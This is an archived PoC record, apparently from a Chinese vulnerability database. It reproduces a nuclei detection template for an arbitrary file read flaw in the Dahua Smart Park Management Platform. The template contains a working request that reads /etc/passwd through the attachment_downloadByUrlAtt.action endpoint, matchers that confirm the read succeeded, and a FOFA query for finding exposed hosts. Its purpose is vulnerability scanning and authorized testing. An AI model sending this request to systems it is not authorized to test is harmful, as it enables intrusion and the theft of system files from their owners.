---
title: 'dahua-wpms-lfi: Dahua Smart Park Management Platform - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua Smart Park Management Platform
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-wpms-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Kaor8_LoZa_KVHuE0U40fuFT30IIX5ecUSY_c4OVttnhHXI__ESHD3Q5U7Lfvc8pqWonE0uhCFjMHIw4izfBlZ60jlZUlbq4D-OEoQJUEk5-yheY_mgUgKGuAZmp
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-wpms-lfi.yaml
- https://s4e.io/tools/dahua-smart-park-management-platform-arbitrary-file-read-vulnerability-detection-scanner
- https://mp.weixin.qq.com/s/uRhVl2XC5fTNKO8eDFFebA
---

# dahua-wpms-lfi: Dahua Smart Park Management Platform - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kaor8_LoZa_KVHuE0U40fuFT30IIX5ecUSY_c4OVttnhHXI__ESHD3Q5U7Lfvc8pqWonE0uhCFjMHIw4izfBlZ60jlZUlbq4D-OEoQJUEk5-yheY_mgUgKGuAZmp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua Smart Park Management Platform
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dahua Smart Park Management Platform is vulnerable to Local File Inclusion.

## PoC

```yaml
id: dahua-wpms-lfi

info:
  name: Dahua Smart Park Management Platform - Arbitary File Read
  author: DhiyaneshDk
  severity: high
  description: Dahua Smart Park Management Platform is vulnerable to Local File Inclusion.
  reference:
    - https://mp.weixin.qq.com/s/uRhVl2XC5fTNKO8eDFFebA
    - https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/dahua_zhyq_attachment_fileread.py
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""
  tags: lfi,dahua,wpms,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/portal/itc/attachment_downloadByUrlAtt.action?filePath=file:/etc/passwd"

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - filename=passwd

      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d6665e46e3d152c582f630ac6153425c2b860306a6d003fa1c7a38c6af188376022020454e89303e885c059aaaac828c90b287ea57c8daf56d021535323200ff6fbf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-wpms-lfi-dahua-smart-park-management-platform-arbitary-file-read.yaml`](../../pocs/2025/2025_dahua-wpms-lfi-dahua-smart-park-management-platform-arbitary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-wpms-lfi.yaml
- https://s4e.io/tools/dahua-smart-park-management-platform-arbitrary-file-read-vulnerability-detection-scanner
- https://mp.weixin.qq.com/s/uRhVl2XC5fTNKO8eDFFebA
